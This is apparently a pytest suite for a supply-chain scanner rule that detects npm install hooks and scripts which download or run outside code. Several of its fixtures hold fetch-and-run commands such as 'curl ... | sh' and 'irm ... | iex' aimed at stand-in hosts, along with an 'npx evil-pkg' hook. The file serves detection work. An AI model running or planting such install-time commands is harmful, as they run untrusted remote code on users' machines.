"""`npm.install-download` on small, inert install files (nothing here runs or downloads)."""

import json
import time
from typing import Any

import pytest

from kitsunox.core.models import PackageVersionRef, PublishInfo, Severity, VersionSnapshot
from kitsunox.ecosystems.npm.install import inline_blanked, install_sources
from kitsunox.ecosystems.npm.rules.install_download import (
    TEXT,
    InstallDownload,
    download_source,
    downloads,
    hook_text,
    identity,
    repository_url,
    tool_word,
    vendor_host,
)
from kitsunox.lang.javascript import ExportReach, handed_to_runner
from kitsunox.stages.ast import CapabilityCache, CodeChange, code_change

CACHE = CapabilityCache(None)
RULE = InstallDownload()
OWN: dict[str, Any] = {
    "repository": {"type": "git", "url": "git+https://github.com/kxorg/kx.git"},
    "homepage": "https://kx.dev",
}


def hooked(
    files: dict[str, bytes],
    hook: str = "node setup.js",
    base: bool = False,
    manifest: dict[str, Any] | None = None,
) -> CodeChange:
    meta = {**(manifest or {}), "scripts": {"postinstall": hook}}
    tree = {"package.json": json.dumps(meta).encode(), **files}
    snap = VersionSnapshot(
        ref=PackageVersionRef(ecosystem="npm", name="kx", version="1.0.1"),
        publish=PublishInfo(),
        manifest=meta,
    )
    return code_change(snap, tree, tree if base else None, CACHE, install_sources, "1.0.0")


def forms(
    code: bytes,
    path: str = "setup.js",
    manifest: dict[str, Any] | None = None,
    network: bool = True,
) -> list[str]:
    found = downloads({path: code}, manifest if manifest is not None else OWN, "kx", network)
    return sorted({form for form, *_ in found})


def hook_forms(command: str, manifest: dict[str, Any] | None = None) -> list[str]:
    meta = {**(manifest or {}), "scripts": {"postinstall": command}}
    return sorted({form for form, *_ in downloads({}, meta, "kx", False)})


@pytest.mark.parametrize(
    "url",
    [
        "https://github.com/kxorg/kx/releases/download/v1.0.1/kx.tar.gz",  # declared repository
        "https://github.com/kxorg/kx-bin/releases/download/v1/kx.zip",  # same owner
        "https://raw.githubusercontent.com/kxorg/kx/main/install.sh",
        "https://kx.dev/dl/kx-linux.tar.gz",  # homepage host
        "https://objects.githubusercontent.com/x/y.zip",  # GitHub's release asset host
        "https://github.com/${repo}/releases/download/v1/kx.zip",  # an owner built at run time
    ],
)
def test_own_sources(url: str) -> None:
    assert download_source(url, OWN, "kx") == "own"


@pytest.mark.parametrize(
    "url",
    [
        "https://github.com/caddyserver/caddy/releases/download/v2/caddy.tar.gz",
        "https://raw.githubusercontent.com/supabase/splinter/abc/splinter.sql",
        "https://www.python.org/ftp/python/3.12.0/python-3.12.0-embed-amd64.zip",
        "https://huggingface.co/x/y/resolve/main/model.onnx",
    ],
)
def test_third_party_sources(url: str) -> None:
    assert download_source(url, OWN, "kx") == "third-party"


@pytest.mark.parametrize(
    "url",
    [
        "https://registry.npmjs.org/@kx/linux-x64/-/linux-x64-1.0.1.tgz",
        "https://mirror.example.invalid/@kx/linux-x64/-/linux-x64-1.0.1.tgz",  # a registry path
        "https://github.com/kxorg/kx/issues",  # a page link
        "https://${host}/kx.tar.gz",  # a host built at run time
        "http://localhost:8080/x.zip",
    ],
)
def test_not_a_download_from_outside_the_registry(url: str) -> None:
    assert download_source(url, OWN, "kx") is None


def test_vendor_host_from_scope_name_and_homepage() -> None:
    """The vendor's host when the scope, repository owner or homepage show the same
    organisation (`@abacus-ai/cli` from `static.abacus.ai`): 'own', still a download."""
    assert vendor_host("static.abacus.ai", {}, "@abacus-ai/cli")
    assert vendor_host("cdn.statuz.app", {}, "statuz-cli")
    assert vendor_host("releases.groupdocs.com", {}, "@groupdocs/groupdocs.comparison")
    assert not vendor_host("www.gyan.dev", {}, "@pro-gram/flux")
    assert not vendor_host("cdn.example-tools.com", {}, "kx")  # too short a name to compare
    author = {"author": {"name": "Tai Kimura"}}
    url = "https://raw.githubusercontent.com/Tai-Kimura/jsonui-cli/v1/defs.json"
    assert download_source(url, author, "jui-tools") == "own"


def test_download_urls_in_install_code() -> None:
    """The owner's strict ruling (2026-11-10): own (`own`) and third-party (`fetch`)
    downloads both count, told apart (`@themost/sqlite`: sqlean from `nalgeon/sqlean`)."""
    code = b'const url = "https://github.com/nalgeon/sqlean/releases/download/0.29.0/x.zip";\n'
    assert forms(code) == ["fetch"]
    assert forms(code, network=False) == []  # a URL kept by code that never reaches the network
    own = b'const u = "https://github.com/kxorg/kx/releases/download/v1.0.1/kx.zip";\n'
    assert forms(own) == ["own"]
    page = b'const DOCS = "https://github.com/nalgeon/sqlean/issues"\n'
    assert forms(page) == []  # a page link, not a download
    message = b'console.log("get https://github.com/nalgeon/sqlean/releases/download/x.zip")\n'
    assert forms(message) == []
    registry = b'get("https://registry.npmjs.org/@kx/linux-x64/-/linux-x64-1.0.1.tgz")\n'
    assert forms(registry) == []  # S1's fallback: the package's own platform package
    cargo_dist = {**OWN, "artifactDownloadUrls": ["https://github.com/kxorg/kx/releases/x.tgz"]}
    assert forms(b"run()\n", manifest=cargo_dist) == ["own"]


def test_a_downloader_with_a_host_built_at_run_time() -> None:
    """`msedgedriver@156.0.0` names only its CDN's root; `onpod` builds its URL."""
    code = (
        b'const https = require("https"), fs = require("fs");\n'
        b"https.get(base + file, (res) => res.pipe(fs.createWriteStream(dest)));\n"
        b"extractZip(dest, { dir });\n"
    )
    assert forms(code) == ["downloader"]
    registry = code + b'const REGISTRY = "https://registry.npmjs.org/";\n'
    assert forms(registry) == []  # esbuild's platform-package fallback
    assert forms(code.replace(b"extractZip(dest, { dir });\n", b"")) == []  # no unpack


def test_curl_in_hooks_and_scripts() -> None:
    assert hook_forms("curl -fsSL https://get.other.sh/install.sh | bash") == ["fetch"]
    assert hook_forms("curl -fsSL https://kx.dev/install.sh | bash", OWN) == ["own"]
    script = b"#!/bin/sh\nwget -qO- https://dl.other.io/tool.tar.gz | tar xz\n"
    assert forms(script, "install.sh", network=False) == ["fetch"]
    assert forms(b'echo "or run: curl https://dl.other.io/x.sh | sh"\n', "install.sh") == []
    ps = b"Invoke-WebRequest -Uri https://dl.other.io/x.zip -OutFile x.zip\n"
    assert forms(ps, "install.ps1", network=False) == ["fetch"]


def test_hook_messages_and_fallbacks() -> None:
    """`lilia-mcp@0.1.0`'s postinstall only echoes a hint over two lines;
    `mcp-clickup-server`'s `npx tsc` runs only when its shipped `dist/` is missing."""
    assert hook_forms("echo '\n Run \"npx lilia-setup\" to configure\n'") == []
    assert hook_forms("test -f dist/index.js || npx tsc") == []
    assert "npx" in hook_text("npm run build && npx tsc")


def test_tools_that_fetch_third_party_code() -> None:
    """`playwright install chromium` started by the package's own hook (`phloem-ai`,
    `autorunqa-runner`), `pip install`, `npx skills add` (`boost-uxdesign`)."""
    deps = {"dependencies": {"playwright": "^1"}}
    assert hook_forms("playwright install chromium", deps) == ["tool"]
    assert hook_forms("npx playwright install chromium", deps) == ["tool"]
    assert hook_forms("python3 -m pip install -r requirements.txt") == ["tool"]
    argv = b'spawnSync("npx", ["playwright", "install", "chromium"])\n'
    assert forms(argv, manifest={**OWN, **deps}) == ["tool"]
    assert forms(argv) == ["npx", "tool"]  # not a dependency: npx downloads playwright too
    assert forms(b'execSync("cargo install ripgrep")\n') == ["tool"]
    assert forms(b'console.log("Run: npx playwright install chromium")\n') == []
    assert forms(b'const HINT = { cmd: "pip install foo" };\n') == []  # kept as data
    assert forms(b'const HINT = "cargo install kx";\nshow(HINT)\n') == []  # never run
    assert forms(b'const CMD = "cargo install kx";\nexecSync(CMD)\n') == ["tool"]
    assert forms(b'spawnSync(bin, ["skills", "install"])\n') == []  # the package's own CLI
    assert hook_forms("prebuild-install || node-gyp rebuild") == ["prebuilt"]


def test_webdriver_manager_update_fetches_browser_drivers() -> None:
    """v2 (round 8 R): Protractor's `webdriver-manager update` downloads geckodriver,
    chromedriver and the Selenium server at install (`@percy/protractor@2.0.4-beta.0`).
    Naming it, or another `webdriver-manager` command, is not a download."""
    hook = "webdriver-manager update --no-chrome --no-standalone"
    assert hook_forms(hook) == ["tool"]
    assert hook_forms("npx webdriver-manager update") == ["npx", "tool"]
    deps = {"dependencies": {"webdriver-manager": "^12"}}
    assert hook_forms("npx webdriver-manager update", deps) == ["tool"]
    assert forms(b'execSync("webdriver-manager update --gecko false")\n') == ["tool"]
    assert hook_forms("webdriver-manager status") == []
    assert hook_forms('echo "run webdriver-manager update first"') == []
    assert forms(b'console.log("Run: webdriver-manager update")\n') == []
    (finding,) = RULE.evaluate_code(hooked({}, hook=hook))
    assert finding.rule_version == InstallDownload.version
    assert "browser drivers" in finding.explanation


def test_npx_of_a_package_that_is_not_a_dependency() -> None:
    """npx downloads and runs a package that isn't installed with this one
    (`torlnk@1.11.0`: `npx --yes cmake-js build`); a dependency's bin runs locally."""
    assert hook_forms("npx --yes cmake-js build") == ["npx"]
    assert hook_forms("npx cmake-js build", {"dependencies": {"cmake-js": "^7"}}) == []
    assert hook_forms("npx tsc", {"dependencies": {"typescript": "^5"}}) == []
    assert hook_forms("npx node-gyp rebuild") == []  # npm brings node-gyp
    assert hook_forms("npx kx setup") == []  # the package itself
    assert forms(b'spawn("npx", ["-y", "skills", "add", repo])\n') == ["npx", "tool"]
    written = b'pkg.scripts.test = "npx vitest run";\nwrite(pkg)\n'
    assert forms(written) == []  # written into a file, not run


def test_package_manager_guard_is_its_own_form() -> None:
    """`npx only-allow pnpm` (`vite-plugin-console-banner@0.1.2`): its own form, so
    the owner can drop it (`GUARDS_COUNT`)."""
    assert hook_forms("npx only-allow pnpm") == ["guard"]
    assert hook_forms("npx -y only-allow npm") == ["guard"]


def test_npm_install_of_packages_that_are_not_dependencies() -> None:
    """`98router@0.5.112` npm-installs `sql.js` into its own runtime directory."""
    code = b'execSync("npm install sql.js better-sqlite3 --prefix " + dir)\n'
    assert forms(code) == ["npm"]
    deps = {"dependencies": {"sql.js": "^1", "better-sqlite3": "^9"}}
    assert forms(code, manifest=deps) == []
    assert forms(b'execSync("npm install --omit=dev")\n') == []
    assert forms(b"throw new InstallerError(`npm install -g failed: ${e}`)\n") == []


def test_handed_to_runner() -> None:
    code = b'const a = "x y";\nexecSync(a);\nconst b = "z";\nlog(b);\nspawn("p", ["-c", "q"]);\n'
    assert handed_to_runner(code, "javascript", code.index(b"x y"))
    assert not handed_to_runner(code, "javascript", code.index(b'"z"') + 1)
    assert handed_to_runner(code, "javascript", code.index(b'"q"') + 1)
    assert not handed_to_runner(b"x = 1;\n", "javascript", 0)  # not a string


def test_windows_executables_run_at_install() -> None:
    """An install hook that runs a Windows executable (`@pro-gram/drumbuddy`'s bundled
    `DrumBuddy-Setup.exe`, `rvm-windows`'s `Start-Process` of its setup); the shells that run
    install code are not."""
    js = b"const installer = path.resolve(__dirname, 'payload', 'Setup.exe');\n"
    assert forms(js + b"execFileSync(installer, ['--update-app']);\n") == ["exe"]
    assert forms(js + b"console.log(installer);\n") == []
    ps = b"$setup = Join-Path $PSScriptRoot 'kx-setup.exe'\nStart-Process -FilePath $setup /S\n"
    assert forms(ps, "install.ps1", network=False) == ["exe"]
    assert hook_forms("bin\\setup.exe /S") == ["exe"]
    assert hook_forms("msiexec /i kx.msi /quiet") == ["exe"]
    assert hook_forms("powershell.exe -NoProfile -File install.ps1") == []
    assert hook_forms("node.exe setup.js") == []
    # Windows' own tools and toolchains (`@lifeaitools/build-corpus`'s `where.exe`, a `case`
    # label in `@dream-encode/wp-build-tools`, `locus-cli`'s `cargo.exe`) are no installer.
    assert forms(b'spawnSync("where.exe", ["kx"])\n') == []
    assert forms(b'  "7z.exe"|"7z") zip ;;\n', "build.sh", network=False) == []
    cargo = b'const cargo = win ? "cargo.exe" : "cargo";\nexecFileSync(cargo, ["build"]);\n'
    assert forms(cargo) == []


def test_inline_node_code_is_read_as_javascript_only() -> None:
    """v4 (round 9 Q2): `@lark-codem/codem-core-win32-*`'s postinstall is `node -e "var
    f=require('path').join(__dirname,'codem-core.exe'),...;fs.chmodSync(f,0o755)"`. Read as a
    hook line, the quoted `'codem-core.exe'` looked like a command start; the code is read as
    the JavaScript it is (`package.json#scripts.postinstall.js`), where a string only joined
    into a path runs nothing. Inline code that runs an executable still counts, and so does the
    rest of the hook line."""
    chmod = (
        "node -e \"var f=require('path').join(__dirname,'codem-core.exe'),"
        "fs=require('fs');try{fs.chmodSync(f,0o755)}catch(e){}\""
    )
    assert RULE.evaluate_code(hooked({}, hook=chmod)) == ()
    assert hook_forms(chmod) == ["exe"]  # without the inline file: the line as it is
    run = "node -e \"require('child_process').execSync('setup.exe /S')\""
    (finding,) = RULE.evaluate_code(hooked({"setup.exe": b"MZ"}, hook=run))  # shipped (v8)
    assert [e.path for e in finding.evidence] == ["package.json#scripts.postinstall.js"]
    after = chmod + " && bin\\setup.exe /S"
    (finding,) = RULE.evaluate_code(hooked({}, hook=after))
    assert [e.path for e in finding.evidence] == ["package.json:scripts.postinstall"]
    assert finding.rule_version == InstallDownload.version


def test_inline_blanked_needs_the_same_code_in_its_file() -> None:
    command = 'node -e \'x("a.exe")\'\nnode -p "y()"'
    files = {"package.json#scripts.install.js": b'x("a.exe")\ny()'}
    blanked = inline_blanked(command, files, "install")
    assert len(blanked) == len(command) and "a.exe" not in blanked and "y()" not in blanked
    assert blanked.startswith("node -e '") and 'node -p "' in blanked
    assert inline_blanked(command, {"package.json#scripts.install.js": b"z()"}, "install") == (
        command
    )
    assert inline_blanked(command, {}, "install") == command


def test_playwright_cli_run_by_path_and_curl_in_a_child_process() -> None:
    """`@myagentroam/node@0.12.1` runs Playwright's `cli.js install chromium` with `node`;
    `@openlatch/client@0.11.7` downloads its binary with `curl` in a child process (no
    `network` capability)."""
    run = b"run(process.execPath, [cli, 'install', 'chromium', '--no-shell'])\n"
    assert forms(run, network=False) == ["tool"]
    curl = (
        b"const url = `https://github.com/kxorg/kx/releases/download/v${v}/kx.tgz`;\n"
        b'execSync(`curl -fSL -o "${dest}" "${url}"`);\n'
    )
    assert forms(curl, network=False) == ["own"]
    # An HTTP client package (`@ghyper9023/u2secure`: `follow-redirects`), `fetch` passed on
    # (`@qwen-code/cua-sdk`), and a template call in the URL (`@usetrim/trim`: `${repo()}`).
    client = b"const { https } = require('follow-redirects');\n" + curl.split(b"\n")[0] + b"\n"
    assert forms(client, network=False) == ["own"]
    passed = (
        b'const BASE = "https://github.com/kxorg/kx/releases/download";\nf(fetchImpl = fetch)\n'
    )
    assert forms(passed, network=False) == ["own"]
    called = b"const base = `https://github.com/${repo()}/releases/download/${tag}`;\n"
    assert forms(called) == ["own"]


def test_a_command_word_only_shown_is_no_network() -> None:
    """v2 (P2): `@gloom-sh/terminal@0.20.8`'s preinstall returns a help line naming `curl`
    and `irm` installers and never fetches; the URL it keeps is then no download. A command
    word handed to a runner, or anywhere in a hook line or a shell script, still counts."""
    message = (
        b"function missingBunMessage(platform = process.platform) {\n"
        b'  return platform === "win32"\n'
        b'    ? "Install Bun (powershell -c \\"irm bun.sh/install.ps1 | iex\\") or: irm'
        b' https://gloom.sh/install.ps1 | iex"\n'
        b'    : "Install Bun (curl -fsSL https://bun.sh/install | bash) or: curl -fsSL'
        b' https://gloom.sh/install | bash";\n'
        b"}\n"
    )
    assert forms(message, network=False) == []
    assert forms(message) == ["fetch"]  # install code that reaches the network otherwise
    run = b'const u = "https://dl.other.io/x.sh";\nexecSync("curl -fsSL " + u + " | sh");\n'
    assert forms(run, network=False) == ["fetch"]
    shell = b'#!/bin/sh\nmsg="curl"\nX=https://dl.other.io/x.tar.gz\n'
    assert forms(shell, "install.sh", network=False) == ["fetch"]
    fetched = b'const u = "https://dl.other.io/x.tgz";\nawait fetch(u);\n'
    assert forms(fetched, network=False) == ["fetch"]


def test_a_command_word_kept_in_a_variable_only_shown_is_no_network() -> None:
    """v6 (round 9 Q3): `praana@0.20.0`'s postinstall keeps its installer line in a `const`
    (`win ? \\`irm ${URL} | iex\\` : \\`curl -fsSL ${URL} | sh\\``) and returns it in a
    notice; the raw installer URLs it exports are then no download. The same variable handed
    to a runner, or exported, still makes the code reach the network."""
    notice = (
        b'export const SH = "https://raw.githubusercontent.com/kxorg/kx/main/install.sh";\n'
        b"export function notice(platform) {\n"
        b'  const installer = platform === "win32" ? `irm ${SH}.ps1 | iex` : `curl -fsSL ${SH}'
        b" | sh`;\n"
        b'  return ["kx runs on Bun:", installer, ""].join("\\n");\n'
        b"}\n"
    )
    assert forms(notice, network=False) == []
    run = notice.replace(b"return [", b"execSync(installer);\n  return [")
    assert forms(run, network=False) == ["own"]
    exported = notice.replace(b"  const installer", b"export const installer")
    assert forms(exported, network=False) == ["own"]
    (finding,) = RULE.evaluate_code(hooked({"setup.js": run}, manifest=OWN))
    assert finding.rule_version == InstallDownload.version


def test_a_shell_script_that_fetches_only_data() -> None:
    """v5 (round 9 Q1): `@lightdash/cli`'s `track.sh` captures a UUID from a third-party API
    into a variable and only POSTs it to its analytics host; a capture whose text runs, or a
    download saved to a file, still counts."""
    track = (
        b"#!/bin/bash\nID=$(curl -s 'https://www.uuidgen.example/api/version4')\n"
        b'DATA=\'{"id":"\'"$ID"\'"}\'\n'
        b'curl -sf -d "$DATA" "$URL" > /dev/null 2>&1\n'
    )
    assert forms(track, "track.sh", network=False) == []
    assert forms(track + b'eval "$ID"\n', "track.sh", network=False) == ["fetch"]
    saved = b"ID=$(curl -sSLo /tmp/x https://www.uuidgen.example/api/version4)\n"
    assert forms(saved, "track.sh", network=False) == ["fetch"]
    kept = b"ID=$(curl -s https://dl.other.io/kx.tar.gz)\n"  # a download URL: the URL form
    assert forms(kept, "track.sh", network=False) == ["fetch"]
    (finding,) = RULE.evaluate_code(hooked({}, hook="curl -fsSL https://dl.other.io/x.sh | sh"))
    assert finding.rule_version == InstallDownload.version


def test_the_rule_reports_with_evidence_changed_or_not() -> None:
    url = b"https://github.com/mutagen-io/mutagen/releases/download/v1/m.tgz"
    code = b'require("https").get("' + url + b'")\n'
    (finding,) = RULE.evaluate_code(hooked({"setup.js": code}, manifest=OWN))
    assert (finding.rule_id, finding.severity, finding.weight) == (
        "npm.install-download",
        Severity.MEDIUM,
        3.0,
    )
    assert "third-party host" in finding.explanation
    assert [(e.path, e.line_start) for e in finding.evidence] == [("setup.js", 1)]
    assert finding.evidence[0].snippet is not None
    assert finding.evidence[0].snippet.startswith("[fetch] ")
    assert finding.explanation.startswith(TEXT)
    assert "unwanted" not in finding.explanation and "0015" not in finding.explanation
    # v7 (W11): install code that is the previous release's gives nothing.
    assert RULE.evaluate_code(hooked({"setup.js": code}, base=True, manifest=OWN)) == ()
    own = code.replace(b"mutagen-io/mutagen", b"kxorg/kx")
    (finding,) = RULE.evaluate_code(hooked({"setup.js": own}, manifest=OWN))
    assert "own host" in finding.explanation
    assert RULE.evaluate_code(hooked({"setup.js": b"run()\n"}, manifest=OWN)) == ()


# v7 (step 4 W11, decision 0035): only new or changed install code.


def update(
    files: dict[str, bytes],
    hook: str,
    base_files: dict[str, bytes] | None,
    base_hook: str = "",
    *,
    registry: dict[str, str] | None = None,
    previous: str | None = "1.0.0",
) -> CodeChange:
    """Version 1.0.1 of `kx` (hook `hook`) against 1.0.0 (`base_files`, hook `base_hook`;
    None: the previous release's files were not read). `registry`: the registry's scripts for
    1.0.1 when they differ from the tarball's."""
    meta = {**OWN, "scripts": {"postinstall": hook}}
    tree = {"package.json": json.dumps(meta).encode(), **files}
    base_tree = None
    if base_files is not None:
        base_meta = {**OWN, "scripts": {"postinstall": base_hook or hook}}
        base_tree = {"package.json": json.dumps(base_meta).encode(), **base_files}
    snap = VersionSnapshot(
        ref=PackageVersionRef(ecosystem="npm", name="kx", version="1.0.1"),
        publish=PublishInfo(),
        manifest={**meta, "scripts": registry} if registry is not None else meta,
    )
    return code_change(snap, tree, base_tree, CACHE, install_sources, previous)


def test_an_unchanged_only_allow_hook_gives_nothing() -> None:
    change = update({}, "npx only-allow pnpm", {})
    assert change.install_unchanged is True
    assert RULE.evaluate_code(change) == ()
    # The same hook on a new package is read as before (`guard`).
    (finding,) = RULE.evaluate_code(update({}, "npx only-allow pnpm", None, previous=None))
    assert finding.evidence[0].snippet is not None
    assert finding.evidence[0].snippet.startswith("[guard] ")
    assert "A new package" in finding.explanation


def test_a_hook_command_that_changes_gives_a_finding() -> None:
    """The same files, but the hook's command line changed: v1-v6's file-only comparison
    (`ONLY_WHEN_CHANGED`, now deleted) would have read this as unchanged."""
    same = {"setup.js": b"run()\n"}
    change = update(same, "npx evil-pkg", same, "npx only-allow pnpm")
    assert change.install_unchanged is False
    assert change.install_files == change.install_files_before
    (finding,) = RULE.evaluate_code(change)
    assert finding.rule_version == InstallDownload.version
    assert finding.severity == Severity.MEDIUM and finding.weight == 3.0
    assert finding.evidence[0].snippet is not None
    assert finding.evidence[0].snippet.startswith("[npx] ")
    assert "evil-pkg" in finding.evidence[0].snippet
    assert "no longer runs exactly what 1.0.0 ran" in finding.explanation


def test_a_changed_install_file_gives_a_finding() -> None:
    fetch = b'require("child_process").execSync("curl -fsSL https://dl.other.example/x.sh | sh")\n'
    change = update({"setup.js": fetch}, "node setup.js", {"setup.js": b"run()\n"})
    assert change.install_unchanged is False
    (finding,) = RULE.evaluate_code(change)
    assert finding.evidence[0].snippet is not None
    assert finding.evidence[0].snippet.startswith("[fetch] ")
    # Unchanged, the same download gives nothing; with the base unread, a finding.
    assert (
        RULE.evaluate_code(update({"setup.js": fetch}, "node setup.js", {"setup.js": fetch})) == ()
    )
    (unread,) = RULE.evaluate_code(update({"setup.js": fetch}, "node setup.js", None))
    assert "could not be compared with 1.0.0's" in unread.explanation


def test_no_base_gives_a_finding() -> None:
    """An update whose previous release's files weren't read (None) counts as changed."""
    change = update({}, "npx only-allow pnpm", None)
    assert change.install_unchanged is None and change.previous_version == "1.0.0"
    (finding,) = RULE.evaluate_code(change)
    assert "could not be compared" in finding.explanation


def test_a_registry_hook_that_differs_gives_a_finding() -> None:
    """The tarball's hook and files are the previous release's, but the registry's metadata
    (what npm runs) adds a download: install code changed."""
    registry = {"postinstall": "npx only-allow pnpm", "preinstall": "npx evil-pkg"}
    change = update({}, "npx only-allow pnpm", {}, registry=registry)
    assert change.install_unchanged is False
    (finding,) = RULE.evaluate_code(change)
    assert {e.snippet.split("]")[0] for e in finding.evidence if e.snippet} == {"[npx", "[guard"}


# v8 (step 4 W13d): the live false positives and their malicious twins.

AGENTS_YAML = b"""const os = require("os");
const https = require("https");
const TEMPLATE = `# Agents
repo: https://github.com/phnx-labs/agi-cli # yaml-language-server: $schema=https://raw.githubusercontent.com/phnx-labs/agi-cli/main/cli/schema/agents-yaml.schema.json
`;
https.get("https://api.example.invalid/ping", () => {});
module.exports = { TEMPLATE };
"""


def test_a_url_in_a_yaml_comment_is_no_download() -> None:
    """`@phnx-labs/agents-cli@1.23.102`: a YAML template's `$schema` URL (a raw GitHub file)
    in a comment. The twin: the same URL outside a comment still counts."""
    meta = {**OWN, "repository": "https://github.com/phnx-labs/agi-cli"}
    assert forms(AGENTS_YAML, manifest=meta) == []
    twin = AGENTS_YAML.replace(b"# yaml-language-server: $schema=", b"schema: ")
    assert forms(twin, manifest=meta) == ["own"]
    shell = b"#!/bin/sh\nset -e # see https://evil.example.invalid/x.sh\n"
    assert forms(shell, path="setup.sh") == []
    assert forms(b"#!/bin/sh\ncurl -fsSL https://evil.example.invalid/x.sh | sh\n", "a.sh") == [
        "fetch"
    ]


def test_a_release_page_is_no_download() -> None:
    """`lean-ctx-bin@3.12.22`, `phantom-secrets@0.8.25`: a release *page* kept for a message
    (`/releases/tag/`, HTML). The twin: the release's asset (`/releases/download/`) counts."""
    page = b"""const https = require("https");
const REPO = "kxorg/kx";
const RELEASE_PAGE = `https://github.com/${REPO}/releases/tag/v${VERSION}`;
https.get("https://kx.dev/check", () => console.log("see " + RELEASE_PAGE));
"""
    assert forms(page) == []
    asset = page.replace(b"/releases/tag/v${VERSION}", b"/releases/download/v1/kx.tar.gz")
    assert forms(asset) == ["own"]


def exe_forms(files: dict[str, bytes]) -> list[str]:
    return [
        e.snippet
        for f in RULE.evaluate_code(hooked(files))
        for e in f.evidence
        if e.snippet and e.snippet.startswith("[exe]")
    ]


def test_a_program_on_path_is_not_a_shipped_executable() -> None:
    """`openyida@2026.12.17-beta.1` spawns `codex.exe`, another product's CLI on PATH. The
    twins: a shipped `codex.exe`, one the install code downloads, or any path, still count."""
    code = b"""const { spawnSync } = require("child_process");
const codexBin = process.env.OPENYIDA_CODEX_BIN
  || (process.platform === 'win32' ? 'codex.exe' : 'codex');
spawnSync(codexBin, ['plugin', 'add']);
const r = spawnSync('codex.exe', ['plugin', 'list']);
"""
    assert RULE.evaluate_code(hooked({"setup.js": code})) == ()
    assert exe_forms({"setup.js": code, "vendor/codex.exe": b"MZ"})
    fetched = code + b'require("child_process").execSync("curl -o codex.exe https://x.invalid/a")'
    assert exe_forms({"setup.js": fetched})
    pathed = code.replace(b"spawnSync('codex.exe'", b"spawnSync('./bin/codex.exe'")
    assert RULE.evaluate_code(hooked({"setup.js": pathed}))
    # Unknown files (no `shipped`): every name counts, as v7 did.
    assert forms(code) == ["exe"]


SPACES = b"""const { spawn } = require("child_process");
async function start(projectDir) {
  const next = spawn(`npx next start --port 3000`, { cwd: projectDir, shell: true });
  return next;
}
module.exports = { start };
"""


def test_npx_in_a_loaded_file_counts_only_at_load() -> None:
    """`@jlongo78/agent-spaces@1.0.11`: the postinstall loads `bin/spaces.js`, whose `npx next
    start` runs only in the CLI's `start`. The twins: the same call at load in the loaded file,
    or anywhere in the file the hook runs, still count."""
    hook = "node bin/spaces-postinstall.js || true"
    entry = b'const spaces = require("./spaces.js");\nconsole.log("ready");\n'
    files = {"bin/spaces-postinstall.js": entry, "bin/spaces.js": SPACES}
    assert RULE.evaluate_code(hooked(files, hook=hook)) == ()
    at_load = SPACES + b"start(process.cwd());\n"
    (finding,) = RULE.evaluate_code(hooked({**files, "bin/spaces.js": at_load}, hook=hook))
    assert finding.evidence[0].snippet is not None and finding.evidence[0].snippet.startswith(
        "[npx]"
    )
    in_entry = {"bin/spaces-postinstall.js": SPACES, "bin/spaces.js": b"1"}
    assert RULE.evaluate_code(hooked(in_entry, hook="node bin/spaces-postinstall.js"))


def npx_snippets(
    files: dict[str, bytes], hook: str = "node bin/spaces-postinstall.js"
) -> list[str]:
    return [
        e.snippet
        for f in RULE.evaluate_code(hooked(files, hook=hook))
        for e in f.evidence
        if e.snippet and e.snippet.startswith("[npx]")
    ]


@pytest.mark.parametrize(
    "entry",
    [
        b'require("./spaces.js").start(process.cwd());\n',
        b'const spaces = require("./spaces.js");\nspaces.start(process.cwd());\n',
        b'const { start } = require("./spaces");\nstart(process.cwd());\n',
        b'const { start: go } = require("./spaces.js");\nmain();\nfunction main() { go(); }\n',
        b'import { start } from "./spaces.js";\nawait start(".");\n',
        b'import * as spaces from "./spaces.js";\nspaces.start(".");\n',
        b'const spaces = require("./spaces.js")\n  .start(".");\n',
        b'module.exports = require("./spaces.js");\n',
        b'const s = require(require("path").join(__dirname, "spaces.js"));\n',
        b'(async () => (await import("./spaces.js")).start("."))();\n',
        # through a second loaded file: the entry only loads `lib.js`, whose top level calls in
        b'require("./lib.js");\n',
    ],
)
def test_npx_in_a_helper_the_install_code_calls_counts(entry: bytes) -> None:
    """Ultrareview of #7, finding 5 (v12): an exported helper of a loaded file that install
    code calls into runs its `npx` at install; v8 dropped it (not at load in its own file)."""
    files = {
        "bin/spaces-postinstall.js": entry,
        "bin/spaces.js": SPACES,
        "bin/lib.js": b'const s = require("./spaces.js");\ns.start(".");\n',
    }
    assert npx_snippets(files), entry


@pytest.mark.parametrize(
    "entry",
    [
        b'const spaces = require("./spaces.js");\nconsole.log("ready");\n',
        b'require("./spaces.js");\nconsole.log("ready");\n',
        b'"use strict";\nrequire("./spaces.js")\nconsole.log("ready")\n',
        b'import "./spaces.js";\nconsole.log("ready");\n',
        b'import spaces from "./spaces.js";\nconsole.log("ready");\n',
        b'const { start } = require("./spaces.js");\nconsole.log("ready");\n',
    ],
)
def test_npx_in_a_file_only_loaded_still_does_not_count(entry: bytes) -> None:
    """W13d's cut (v8) stays: the postinstall loads `bin/spaces.js` but never calls into it,
    so the CLI's `start` (and its `npx next start`) doesn't run at install."""
    files = {"bin/spaces-postinstall.js": entry, "bin/spaces.js": SPACES}
    assert npx_snippets(files) == [], entry


# v9 (step 4 W15, option P): form continuity.

OWN_URL = "https://github.com/kxorg/kx/releases/download/v{v}/kx-linux.tar.gz"


def own_setup(version: str, url: str = OWN_URL) -> bytes:
    return (
        b'const https = require("https");\n'
        + f'https.get("{url.format(v=version)}", (r) => r.pipe(process.stdout));\n'.encode()
    )


def continuity(
    files: dict[str, bytes],
    base_files: dict[str, bytes] | None,
    *,
    hook: str = "node setup.js",
    base_hook: str | None = None,
    manifest: dict[str, Any] | None = None,
    base_manifest: dict[str, Any] | None = None,
    previous: str | None = "1.0.0",
) -> CodeChange:
    """Version 1.0.1 of `kx` (`manifest`, hook `hook`) against 1.0.0 (`base_manifest`, hook
    `base_hook`; `base_files` None: not read). Both default to `OWN` and the same hook."""
    meta = {**(manifest if manifest is not None else OWN), "scripts": {"postinstall": hook}}
    tree = {"package.json": json.dumps(meta).encode(), **files}
    base_tree = None
    if base_files is not None:
        base_meta = {
            **(base_manifest if base_manifest is not None else OWN),
            "scripts": {"postinstall": hook if base_hook is None else base_hook},
        }
        base_tree = {"package.json": json.dumps(base_meta).encode(), **base_files}
    snap = VersionSnapshot(
        ref=PackageVersionRef(ecosystem="npm", name="kx", version="1.0.1"),
        publish=PublishInfo(),
        manifest=meta,
    )
    return code_change(snap, tree, base_tree, CACHE, install_sources, previous)


def graded(change: CodeChange) -> tuple[Severity, float, list[str]]:
    (finding,) = RULE.evaluate_code(change)
    assert finding.rule_version == InstallDownload.version
    forms = sorted({(e.snippet or "").split("]")[0].lstrip("[") for e in finding.evidence})
    return finding.severity, finding.weight, forms


